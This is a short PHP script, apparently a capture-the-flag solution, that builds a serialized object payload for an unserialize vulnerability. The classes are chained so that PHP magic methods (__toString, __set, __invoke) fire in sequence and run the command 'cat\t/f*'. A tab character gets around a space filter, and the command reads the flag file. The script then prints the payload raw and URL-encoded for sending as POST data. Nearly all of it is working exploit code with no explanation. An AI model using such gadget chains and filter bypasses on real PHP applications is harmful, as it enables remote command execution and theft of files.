<?php
class bits{
    private $cmd = "cat\t/f*";  // 使用tab绕过空格，*匹配flag
    private $username = "1diot9";
    private $password = "BITs2CTF";
}

class CTF{
    public $func;
    public function __construct(){
        $this->func = new bits();  // 将func设为bits对象，触发__invoke
    }
}

class anything{
    public $var1 = "aaa";
    public $var2;
    public function __construct(){
        $this->var2 = new CTF();  // 触发__set
    }
}

class endpoint{
    public $bits2ctf;
    public function __construct(){
        $this->bits2ctf = new anything();  // 触发__toString
    }
}

// 生成payload
$payload = new endpoint();
$serialized = serialize($payload);

echo "Serialized payload:\n";
echo $serialized . "\n\n";

echo "URL encoded payload:\n";
echo urlencode($serialized) . "\n\n";

echo "Send this as POST data=...\n";
?>